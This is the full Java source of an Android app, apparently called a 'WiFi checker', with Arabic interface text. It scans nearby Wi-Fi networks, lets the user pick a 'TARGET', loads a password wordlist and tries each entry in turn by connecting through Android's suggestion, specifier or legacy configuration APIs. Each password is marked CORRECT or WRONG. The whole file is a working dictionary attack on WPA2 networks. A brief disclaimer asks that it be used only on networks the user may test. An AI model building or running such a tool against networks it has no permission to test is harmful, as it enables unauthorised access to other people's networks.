package com.tyz.wifichk;

import android.Manifest;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.net.NetworkRequest;
import android.net.Uri;
import android.net.wifi.ScanResult;
import android.net.wifi.WifiConfiguration;
import android.net.wifi.WifiManager;
import android.net.wifi.WifiNetworkSpecifier;
import android.net.wifi.WifiNetworkSuggestion;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.OpenableColumns;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.ScrollView;
import android.widget.TextView;

import java.io.BufferedReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.util.ArrayList;
import java.util.Collections;
import java.util.List;

public class MainActivity extends android.app.Activity {

    private static final int PERM_REQ = 100;
    private static final int FILE_PICK = 200;
    private static final int BG = 0xFF0A0A0A;
    private static final int BG_CARD = 0xFF1A1A1A;
    private static final int BG_LIST = 0xFF2A2A2A;
    private static final int WHITE = 0xFFFFFFFF;
    private static final int DIM = 0xFF777777;
    private static final int GREEN = 0xFF00E676;
    private static final int RED = 0xFFFF1744;
    private static final int YELLOW = 0xFFFFD600;
    private static final int ACCENT = 0xFF448AFF;

    private WifiManager wifiManager;
    private ConnectivityManager connManager;
    private Handler handler = new Handler(Looper.getMainLooper());

    // tabs
    private static final int TAB_SEARCH = 0;
    private static final int TAB_CHECK = 1;
    private static final int TAB_SUPPORT = 2;
    private int currentTab = TAB_SEARCH;

    // search tab
    private LinearLayout searchPage;
    private LinearLayout networkListLayout;

    // check tab
    private LinearLayout checkPage;
    private TextView targetText;
    private TextView checkTimeText;
    private TextView wordlistNameText;
    private ProgressBar progressBar;
    private LinearLayout passwordListLayout;
    private ScrollView passwordScroll;
    private TextView startBtnText;
    private View startBtn;

    // support tab
    private LinearLayout supportPage;

    // bottom nav
    private TextView navSearch, navCheck, navSupport;

    // state
    private String selectedSSID = null;
    private String selectedBSSID = null;
    private List<String> wordlist = new ArrayList<>();
    private String wlFileName = "";
    private List<TextView> statusLabels = new ArrayList<>();

    private ConnectivityManager.NetworkCallback activeCallback = null;
    private List<WifiNetworkSuggestion> pendingSuggestions = new ArrayList<>();
    private boolean suggestionFallback = false;
    private volatile boolean running = false;
    private volatile boolean stopRequested = false;
    private long startTime = 0;
    private int currentIndex = 0;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        wifiManager = (WifiManager) getApplicationContext().getSystemService(WIFI_SERVICE);
        connManager = (ConnectivityManager) getSystemService(CONNECTIVITY_SERVICE);
        setContentView(buildUI());
        requestPerms();
    }

    private void requestPerms() {
        List<String> p = new ArrayList<>();
        p.add(Manifest.permission.ACCESS_FINE_LOCATION);
        p.add(Manifest.permission.ACCESS_COARSE_LOCATION);
        if (Build.VERSION.SDK_INT >= 33) p.add(Manifest.permission.NEARBY_WIFI_DEVICES);
        boolean need = false;
        for (String s : p) if (checkSelfPermission(s) != PackageManager.PERMISSION_GRANTED) { need = true; break; }
        if (need) requestPermissions(p.toArray(new String[0]), PERM_REQ);
        else startScan();
    }

    @Override
    public void onRequestPermissionsResult(int r, String[] p, int[] g) {
        if (r == PERM_REQ) {
            boolean ok = true;
            for (int v : g) if (v != PackageManager.PERMISSION_GRANTED) { ok = false; break; }
            if (ok) startScan();
        }
    }

    // ─── MAIN UI ───────────────────────────────────────────────

    private View buildUI() {
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(BG);

        // content area (weight=1)
        FrameLayout content = new FrameLayout(this);
        content.setId(View.generateViewId());

        searchPage = buildSearchPage();
        checkPage = buildCheckPage();
        supportPage = buildSupportPage();

        content.addView(searchPage, new FrameLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT));
        content.addView(checkPage, new FrameLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT));
        content.addView(supportPage, new FrameLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT));

        checkPage.setVisibility(View.GONE);
        supportPage.setVisibility(View.GONE);

        root.addView(content, new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, 0, 1f));

        // bottom nav
        root.addView(buildBottomNav(), new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));

        return root;
    }

    // ─── SEARCH PAGE ───────────────────────────────────────────

    private LinearLayout buildSearchPage() {
        LinearLayout page = new LinearLayout(this);
        page.setOrientation(LinearLayout.VERTICAL);

        // top bar
        LinearLayout topBar = new LinearLayout(this);
        topBar.setOrientation(LinearLayout.HORIZONTAL);
        topBar.setGravity(Gravity.CENTER_VERTICAL);
        topBar.setPadding(dp(16), dp(40), dp(16), dp(12));

        // instruction text
        TextView instr = new TextView(this);
        instr.setText("اضغط ع ايقونه الواي فاي يلي في جهازك ثم عد للتطبيق لكي تظهر الشبكات الغريبه منك");
        instr.setTextSize(TypedValue.COMPLEX_UNIT_SP, 15);
        instr.setTextColor(WHITE);
        instr.setGravity(Gravity.RIGHT);
        topBar.addView(instr, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        // search button
        TextView searchBtn = new TextView(this);
        searchBtn.setText("بحث");
        searchBtn.setTextSize(TypedValue.COMPLEX_UNIT_SP, 18);
        searchBtn.setTextColor(WHITE);
        searchBtn.setTypeface(Typeface.DEFAULT_BOLD);
        searchBtn.setPadding(dp(16), 0, 0, 0);
        searchBtn.setClickable(true);
        searchBtn.setOnClickListener(v -> startScan());
        topBar.addView(searchBtn);

        page.addView(topBar, matchWrap());

        // network list
        ScrollView scroll = new ScrollView(this);
        networkListLayout = new LinearLayout(this);
        networkListLayout.setOrientation(LinearLayout.VERTICAL);
        networkListLayout.setPadding(dp(16), dp(8), dp(16), dp(16));
        scroll.addView(networkListLayout);

        page.addView(scroll, new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, 0, 1f));

        return page;
    }

    // ─── CHECK PAGE ────────────────────────────────────────────

    private LinearLayout buildCheckPage() {
        LinearLayout page = new LinearLayout(this);
        page.setOrientation(LinearLayout.VERTICAL);

        // top bar: "فحص" title + "بدء ▶" button
        LinearLayout topBar = new LinearLayout(this);
        topBar.setOrientation(LinearLayout.HORIZONTAL);
        topBar.setGravity(Gravity.CENTER_VERTICAL);
        topBar.setPadding(dp(16), dp(40), dp(16), dp(12));

        TextView title = new TextView(this);
        title.setText("فحص");
        title.setTextSize(TypedValue.COMPLEX_UNIT_SP, 22);
        title.setTextColor(WHITE);
        title.setTypeface(Typeface.DEFAULT_BOLD);
        topBar.addView(title, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        startBtnText = new TextView(this);
        startBtnText.setText("▶  بدء");
        startBtnText.setTextSize(TypedValue.COMPLEX_UNIT_SP, 16);
        startBtnText.setTextColor(WHITE);
        startBtnText.setTypeface(Typeface.DEFAULT_BOLD);
        startBtnText.setClickable(true);
        startBtn = startBtnText;
        startBtnText.setOnClickListener(v -> onStartStop());
        topBar.addView(startBtnText);

        page.addView(topBar, matchWrap());

        // info section
        LinearLayout infoSection = new LinearLayout(this);
        infoSection.setOrientation(LinearLayout.VERTICAL);
        infoSection.setPadding(dp(16), 0, dp(16), 0);

        targetText = new TextView(this);
        targetText.setText("📶  TARGET :  —");
        targetText.setTextSize(TypedValue.COMPLEX_UNIT_SP, 16);
        targetText.setTextColor(WHITE);
        targetText.setTypeface(Typeface.DEFAULT_BOLD);
        infoSection.addView(targetText, matchWrap());

        checkTimeText = new TextView(this);
        checkTimeText.setText("🛡  Check time:  0.0");
        checkTimeText.setTextSize(TypedValue.COMPLEX_UNIT_SP, 16);
        checkTimeText.setTextColor(WHITE);
        checkTimeText.setTypeface(Typeface.DEFAULT_BOLD);
        LinearLayout.LayoutParams ctLp = matchWrap();
        ctLp.topMargin = dp(8);
        infoSection.addView(checkTimeText, ctLp);

        // wordlist name row
        LinearLayout wlRow = new LinearLayout(this);
        wlRow.setOrientation(LinearLayout.HORIZONTAL);
        wlRow.setGravity(Gravity.CENTER_VERTICAL);
        LinearLayout.LayoutParams wlLp = matchWrap();
        wlLp.topMargin = dp(8);

        wordlistNameText = new TextView(this);
        wordlistNameText.setText("📂  —");
        wordlistNameText.setTextSize(TypedValue.COMPLEX_UNIT_SP, 16);
        wordlistNameText.setTextColor(WHITE);
        wordlistNameText.setTypeface(Typeface.DEFAULT_BOLD);
        wordlistNameText.setClickable(true);
        wordlistNameText.setOnClickListener(v -> { if (!running) pickFile(); });
        wlRow.addView(wordlistNameText, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        infoSection.addView(wlRow, wlLp);

        page.addView(infoSection, matchWrap());

        // progress bar
        progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        progressBar.setMax(100);
        progressBar.setProgress(0);
        LinearLayout.LayoutParams pbLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(4));
        pbLp.topMargin = dp(12);
        pbLp.leftMargin = dp(16);
        pbLp.rightMargin = dp(16);
        page.addView(progressBar, pbLp);

        // password list
        passwordScroll = new ScrollView(this);
        passwordScroll.setBackground(makeRoundRect(BG_LIST, dp(0)));
        LinearLayout.LayoutParams psLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, 0, 1f);
        psLp.topMargin = dp(8);
        psLp.leftMargin = dp(12);
        psLp.rightMargin = dp(12);

        passwordListLayout = new LinearLayout(this);
        passwordListLayout.setOrientation(LinearLayout.VERTICAL);
        passwordListLayout.setPadding(dp(10), dp(6), dp(10), dp(6));
        passwordScroll.addView(passwordListLayout);

        page.addView(passwordScroll, psLp);

        return page;
    }

    // ─── SUPPORT PAGE ──────────────────────────────────────────

    private LinearLayout buildSupportPage() {
        LinearLayout page = new LinearLayout(this);
        page.setOrientation(LinearLayout.VERTICAL);
        page.setGravity(Gravity.CENTER);
        page.setPadding(dp(24), dp(60), dp(24), dp(24));

        TextView t = new TextView(this);
        t.setText("الدعم");
        t.setTextSize(TypedValue.COMPLEX_UNIT_SP, 22);
        t.setTextColor(WHITE);
        t.setTypeface(Typeface.DEFAULT_BOLD);
        t.setGravity(Gravity.CENTER);
        page.addView(t, matchWrap());

        TextView info = new TextView(this);
        info.setText("\nفاحص WiFi v1.0\n\n" +
                "تذكير // انا غير مسؤال عن استخدامك الخطاء\n" +
                "استخدمه على شبكات مسرحة لك اختراقها\n\n" +
                "الخطوات:\n" +
                "1. تاب \"بحث\" — مسح الشبكات\n" +
                "2. اضغط على الشبكة\n" +
                "3. تاب \"فحص\" — حمّل ملف كلمات المرور\n" +
                "4. اضغط \"بدء\" وانتظر\n\n" +
                "@4.tyz");
        info.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14);
        info.setTextColor(DIM);
        info.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams iLp = matchWrap();
        iLp.topMargin = dp(16);
        page.addView(info, iLp);

        return page;
    }

    // ─── BOTTOM NAV ────────────────────────────────────────────

    private LinearLayout buildBottomNav() {
        LinearLayout nav = new LinearLayout(this);
        nav.setOrientation(LinearLayout.HORIZONTAL);
        nav.setBackgroundColor(0xFF111111);
        nav.setGravity(Gravity.CENTER);
        nav.setPadding(0, dp(8), 0, dp(8));

        navSearch = makeNavItem("🔍", "بحث", () -> switchTab(TAB_SEARCH));
        navCheck = makeNavItem("📊", "فحص", () -> switchTab(TAB_CHECK));
        navSupport = makeNavItem("ⓘ", "الدعم", () -> switchTab(TAB_SUPPORT));

        nav.addView(navSearch, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        nav.addView(navCheck, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        nav.addView(navSupport, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        updateNavColors();
        return nav;
    }

    private TextView makeNavItem(String icon, String label, Runnable action) {
        TextView tv = new TextView(this);
        tv.setText(icon + "\n" + label);
        tv.setTextSize(TypedValue.COMPLEX_UNIT_SP, 13);
        tv.setGravity(Gravity.CENTER);
        tv.setPadding(0, dp(4), 0, dp(4));
        tv.setClickable(true);
        tv.setOnClickListener(v -> action.run());
        return tv;
    }

    private void switchTab(int tab) {
        if (running && tab != TAB_CHECK) return; // can't switch while running
        currentTab = tab;
        searchPage.setVisibility(tab == TAB_SEARCH ? View.VISIBLE : View.GONE);
        checkPage.setVisibility(tab == TAB_CHECK ? View.VISIBLE : View.GONE);
        supportPage.setVisibility(tab == TAB_SUPPORT ? View.VISIBLE : View.GONE);
        updateNavColors();
    }

    private void updateNavColors() {
        navSearch.setTextColor(currentTab == TAB_SEARCH ? WHITE : DIM);
        navCheck.setTextColor(currentTab == TAB_CHECK ? WHITE : DIM);
        navSupport.setTextColor(currentTab == TAB_SUPPORT ? WHITE : DIM);
    }

    // ─── SCAN ──────────────────────────────────────────────────

    private void startScan() {
        if (!wifiManager.isWifiEnabled()) return;
        registerReceiver(new BroadcastReceiver() {
            @Override
            public void onReceive(Context ctx, Intent i) {
                try { unregisterReceiver(this); } catch (Exception ignored) {}
                showNetworks();
            }
        }, new IntentFilter(WifiManager.SCAN_RESULTS_AVAILABLE_ACTION));
        if (!wifiManager.startScan()) handler.postDelayed(this::showNetworks, 500);
    }

    private void showNetworks() {
        List<ScanResult> results;
        try { results = wifiManager.getScanResults(); } catch (SecurityException e) { return; }

        java.util.Map<String, ScanResult> best = new java.util.LinkedHashMap<>();
        for (ScanResult r : results) {
            if (r.SSID == null || r.SSID.isEmpty()) continue;
            ScanResult ex = best.get(r.SSID);
            if (ex == null || r.level > ex.level) best.put(r.SSID, r);
        }
        List<ScanResult> filtered = new ArrayList<>(best.values());
        Collections.sort(filtered, (a, b) -> b.level - a.level);

        networkListLayout.removeAllViews();
        for (ScanResult r : filtered) {
            LinearLayout row = new LinearLayout(this);
            row.setOrientation(LinearLayout.HORIZONTAL);
            row.setGravity(Gravity.CENTER_VERTICAL);
            row.setPadding(dp(8), dp(16), dp(8), dp(16));
            row.setClickable(true);

            // wifi icon
            TextView icon = new TextView(this);
            int bars = WifiManager.calculateSignalLevel(r.level, 4);
            icon.setText("📶");
            icon.setTextSize(TypedValue.COMPLEX_UNIT_SP, 20);
            LinearLayout.LayoutParams iLp = lp(ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
            iLp.rightMargin = dp(14);
            row.addView(icon, iLp);

            // name
            TextView name = new TextView(this);
            name.setText(r.SSID);
            name.setTextSize(TypedValue.COMPLEX_UNIT_SP, 16);
            name.setTextColor(WHITE);
            name.setTypeface(Typeface.DEFAULT_BOLD);
            row.addView(name, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

            final ScanResult sr = r;
            row.setOnClickListener(v -> {
                selectedSSID = sr.SSID;
                selectedBSSID = sr.BSSID;
                targetText.setText("📶  TARGET :  " + sr.SSID);
                checkTimeText.setText("🛡  Check time:  0.0");
                // auto switch to check tab
                switchTab(TAB_CHECK);
            });

            networkListLayout.addView(row, matchWrap());

            // divider
            View div = new View(this);
            div.setBackgroundColor(0xFF222222);
            networkListLayout.addView(div, new LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT, dp(1)));
        }
    }

    // ─── FILE PICKER ───────────────────────────────────────────

    private void pickFile() {
        if (running) return;
        Intent intent = new Intent(Intent.ACTION_OPEN_DOCUMENT);
        intent.addCategory(Intent.CATEGORY_OPENABLE);
        intent.setType("text/*");
        try { startActivityForResult(intent, FILE_PICK); }
        catch (Exception e) {
            Intent fb = new Intent(Intent.ACTION_GET_CONTENT);
            fb.setType("*/*");
            startActivityForResult(fb, FILE_PICK);
        }
    }

    @Override
    protected void onActivityResult(int req, int res, Intent data) {
        if (req == FILE_PICK && res == RESULT_OK && data != null && data.getData() != null) {
            loadWordlist(data.getData());
        }
    }

    private void loadWordlist(Uri uri) {
        wordlist.clear();
        try {
            String name = "wordlist.txt";
            try (Cursor c = getContentResolver().query(uri, null, null, null, null)) {
                if (c != null && c.moveToFirst()) {
                    int idx = c.getColumnIndex(OpenableColumns.DISPLAY_NAME);
                    if (idx >= 0) name = c.getString(idx);
                }
            }
            // remove extension
            if (name.contains(".")) name = name.substring(0, name.lastIndexOf('.'));
            wlFileName = name;

            InputStream is = getContentResolver().openInputStream(uri);
            BufferedReader reader = new BufferedReader(new InputStreamReader(is));
            String line;
            while ((line = reader.readLine()) != null) {
                line = line.trim();
                if (!line.isEmpty()) wordlist.add(line);
            }
            reader.close();
        } catch (Exception e) {
            wordlist.clear();
            return;
        }

        if (wordlist.isEmpty()) return;

        wordlistNameText.setText("📂  " + wlFileName);

        // build password list with ON QUEUE status
        passwordListLayout.removeAllViews();
        statusLabels.clear();

        for (int i = 0; i < wordlist.size(); i++) {
            LinearLayout row = new LinearLayout(this);
            row.setOrientation(LinearLayout.HORIZONTAL);
            row.setGravity(Gravity.CENTER_VERTICAL);
            row.setPadding(dp(6), dp(7), dp(6), dp(7));

            // number
            TextView num = new TextView(this);
            num.setText(String.valueOf(i + 1));
            num.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14);
            num.setTextColor(DIM);
            num.setTypeface(Typeface.DEFAULT_BOLD);
            LinearLayout.LayoutParams nLp = lp(dp(32), ViewGroup.LayoutParams.WRAP_CONTENT);
            row.addView(num, nLp);

            // password
            TextView pass = new TextView(this);
            pass.setText(wordlist.get(i));
            pass.setTextSize(TypedValue.COMPLEX_UNIT_SP, 15);
            pass.setTextColor(WHITE);
            pass.setTypeface(Typeface.DEFAULT_BOLD);
            row.addView(pass, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

            // status
            TextView status = new TextView(this);
            status.setText("ON QUEUE");
            status.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12);
            status.setTextColor(DIM);
            status.setTypeface(Typeface.DEFAULT_BOLD);
            row.addView(status);

            statusLabels.add(status);
            passwordListLayout.addView(row, matchWrap());
        }

        progressBar.setMax(wordlist.size());
        progressBar.setProgress(0);
    }

    // ─── START / STOP ──────────────────────────────────────────

    private void onStartStop() {
        if (running) {
            stopRequested = true;
            startBtnText.setText("⏳ ...");
            return;
        }

        if (selectedSSID == null) {
            targetText.setText("📶  TARGET :  ⚠ اختر شبكة أولاً");
            return;
        }
        if (wordlist.isEmpty()) {
            wordlistNameText.setText("📂  ⚠ حمّل ملف أولاً");
            return;
        }

        // reset all statuses
        for (TextView tv : statusLabels) {
            tv.setText("ON QUEUE");
            tv.setTextColor(DIM);
        }

        running = true;
        stopRequested = false;
        currentIndex = 0;
        startTime = System.currentTimeMillis();
        startBtnText.setText("⏹  إيقاف");
        startBtnText.setTextColor(RED);
        progressBar.setMax(wordlist.size());
        progressBar.setProgress(0);

        runNext();
    }

    private void runNext() {
        if (stopRequested || currentIndex >= wordlist.size()) {
            handler.post(() -> finishCheck(false, null));
            return;
        }

        final int idx = currentIndex;
        final String pass = wordlist.get(idx);

        handler.post(() -> {
            // update status to CHECKING
            if (idx < statusLabels.size()) {
                statusLabels.get(idx).setText("CHECKING");
                statusLabels.get(idx).setTextColor(YELLOW);
            }
            progressBar.setProgress(idx + 1);
            float elapsed = (System.currentTimeMillis() - startTime) / 1000f;
            checkTimeText.setText("🛡  Check time:  " + String.format("%.1f", elapsed));

            // scroll to current
            if (idx < passwordListLayout.getChildCount()) {
                View child = passwordListLayout.getChildAt(idx);
                passwordScroll.smoothScrollTo(0, child.getTop());
            }
        });

        tryPassword(selectedSSID, pass, success -> {
            handler.post(() -> {
                if (idx < statusLabels.size()) {
                    if (success) {
                        statusLabels.get(idx).setText("✔ CORRECT");
                        statusLabels.get(idx).setTextColor(GREEN);
                    } else {
                        statusLabels.get(idx).setText("WRONG");
                        statusLabels.get(idx).setTextColor(RED);
                    }
                }
            });

            if (success) {
                handler.post(() -> finishCheck(true, pass));
            } else {
                currentIndex++;
                runNext();
            }
        });
    }

    private void finishCheck(boolean found, String password) {
        running = false;
        startBtnText.setText("▶  بدء");
        startBtnText.setTextColor(WHITE);

        float elapsed = (System.currentTimeMillis() - startTime) / 1000f;
        checkTimeText.setText("🛡  Check time:  " + String.format("%.1f", elapsed));

        if (found) {
            targetText.setText("📶  TARGET :  " + selectedSSID + "  ✔");
        }
    }

    // ─── WIFI TEST ─────────────────────────────────────────────

    private interface PassCB { void onResult(boolean ok); }

    private void tryPassword(String ssid, String pass, PassCB cb) {
        if (Build.VERSION.SDK_INT >= 29) tryModern(ssid, pass, cb);
        else tryLegacy(ssid, pass, cb);
    }

    @SuppressWarnings("NewApi")
    private void tryModern(String ssid, String pass, PassCB cb) {
        if (Build.VERSION.SDK_INT < 29) return;

        // If suggestion API was rejected before, use specifier fallback
        if (suggestionFallback) {
            trySpecifier(ssid, pass, cb);
            return;
        }

        // Clean previous suggestions
        if (!pendingSuggestions.isEmpty()) {
            try { wifiManager.removeNetworkSuggestions(pendingSuggestions); } catch (Exception e) {}
            pendingSuggestions.clear();
        }

        // Build suggestion — NO DIALOG, just a one-time notification
        WifiNetworkSuggestion s = new WifiNetworkSuggestion.Builder()
                .setSsid(ssid)
                .setWpa2Passphrase(pass)
                .build();
        pendingSuggestions = new ArrayList<>();
        pendingSuggestions.add(s);

        int status = wifiManager.addNetworkSuggestions(pendingSuggestions);
        if (status != WifiManager.STATUS_NETWORK_SUGGESTIONS_SUCCESS) {
            // App not allowed to suggest — fall back to specifier
            pendingSuggestions.clear();
            suggestionFallback = true;
            trySpecifier(ssid, pass, cb);
            return;
        }

        // Nudge system to try the suggestion
        try { wifiManager.disconnect(); } catch (Exception e) {}
        try { wifiManager.reconnect(); } catch (Exception e) {}

        // Fast poll for connection — 300ms intervals, 2s max
        final boolean[] done = {false};
        final int[] count = {0};
        final Runnable[] poll = new Runnable[1];
        poll[0] = () -> {
            if (done[0] || stopRequested) {
                if (!done[0]) {
                    done[0] = true;
                    try { wifiManager.removeNetworkSuggestions(pendingSuggestions); } catch (Exception e) {}
                    pendingSuggestions.clear();
                    cb.onResult(false);
                }
                return;
            }
            count[0]++;
            try {
                android.net.wifi.WifiInfo info = wifiManager.getConnectionInfo();
                if (info != null && info.getSSID() != null) {
                    String cur = info.getSSID().replace("\"", "");
                    if (cur.equals(ssid)) {
                        done[0] = true;
                        try { wifiManager.removeNetworkSuggestions(pendingSuggestions); } catch (Exception e) {}
                        pendingSuggestions.clear();
                        cb.onResult(true);
                        return;
                    }
                }
            } catch (Exception e) {}

            if (count[0] >= 7) { // 7 * 300ms = 2.1s
                done[0] = true;
                try { wifiManager.removeNetworkSuggestions(pendingSuggestions); } catch (Exception e) {}
                pendingSuggestions.clear();
                cb.onResult(false);
                return;
            }
            handler.postDelayed(poll[0], 300);
        };
        handler.postDelayed(poll[0], 300);
    }

    // Fallback: WifiNetworkSpecifier — shows dialog but reliable, faster timeout
    @SuppressWarnings("NewApi")
    private void trySpecifier(String ssid, String pass, PassCB cb) {
        if (Build.VERSION.SDK_INT < 29) return;
        if (activeCallback != null) {
            try { connManager.unregisterNetworkCallback(activeCallback); } catch (Exception e) {}
            activeCallback = null;
        }

        WifiNetworkSpecifier spec = new WifiNetworkSpecifier.Builder()
                .setSsid(ssid).setWpa2Passphrase(pass).build();
        NetworkRequest req = new NetworkRequest.Builder()
                .addTransportType(NetworkCapabilities.TRANSPORT_WIFI)
                .setNetworkSpecifier(spec).build();

        final boolean[] done = {false};
        activeCallback = new ConnectivityManager.NetworkCallback() {
            @Override public void onAvailable(Network n) {
                if (done[0]) return; done[0] = true;
                try { connManager.unregisterNetworkCallback(this); } catch (Exception e) {}
                activeCallback = null; cb.onResult(true);
            }
            @Override public void onUnavailable() {
                if (done[0]) return; done[0] = true;
                try { connManager.unregisterNetworkCallback(this); } catch (Exception e) {}
                activeCallback = null; cb.onResult(false);
            }
        };

        try { connManager.requestNetwork(req, activeCallback); }
        catch (Exception e) { cb.onResult(false); return; }

        handler.postDelayed(() -> {
            if (!done[0]) {
                done[0] = true;
                try { connManager.unregisterNetworkCallback(activeCallback); } catch (Exception e) {}
                activeCallback = null; cb.onResult(false);
            }
        }, 3000); // 3s instead of 10s
    }

    @SuppressWarnings("deprecation")
    private void tryLegacy(String ssid, String pass, PassCB cb) {
        WifiConfiguration cfg = new WifiConfiguration();
        cfg.SSID = "\"" + ssid + "\"";
        cfg.preSharedKey = "\"" + pass + "\"";
        cfg.allowedKeyManagement.set(WifiConfiguration.KeyMgmt.WPA_PSK);
        int id = wifiManager.addNetwork(cfg);
        if (id == -1) { cb.onResult(false); return; }
        wifiManager.disconnect();
        if (!wifiManager.enableNetwork(id, true)) { wifiManager.removeNetwork(id); cb.onResult(false); return; }
        handler.postDelayed(() -> {
            android.net.wifi.WifiInfo info = wifiManager.getConnectionInfo();
            boolean ok = info != null && info.getSSID() != null
                    && info.getSSID().replace("\"", "").equals(ssid) && info.getNetworkId() != -1;
            wifiManager.removeNetwork(id);
            wifiManager.reconnect();
            cb.onResult(ok);
        }, 2000);
    }

    // ─── HELPERS ───────────────────────────────────────────────

    private GradientDrawable makeRoundRect(int color, int radius) {
        GradientDrawable d = new GradientDrawable();
        d.setShape(GradientDrawable.RECTANGLE); d.setColor(color); d.setCornerRadius(radius);
        return d;
    }

    private int dp(int v) {
        return (int) TypedValue.applyDimension(TypedValue.COMPLEX_UNIT_DIP, v, getResources().getDisplayMetrics());
    }

    private LinearLayout.LayoutParams matchWrap() {
        return new LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
    }

    private LinearLayout.LayoutParams lp(int w, int h) { return new LinearLayout.LayoutParams(w, h); }
    private LinearLayout.LayoutParams lp(int w, int h, float wt) { return new LinearLayout.LayoutParams(w, h, wt); }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        stopRequested = true;
        if (activeCallback != null) {
            try { connManager.unregisterNetworkCallback(activeCallback); } catch (Exception e) {}
        }
        if (!pendingSuggestions.isEmpty()) {
            try { wifiManager.removeNetworkSuggestions(pendingSuggestions); } catch (Exception e) {}
        }
    }
}
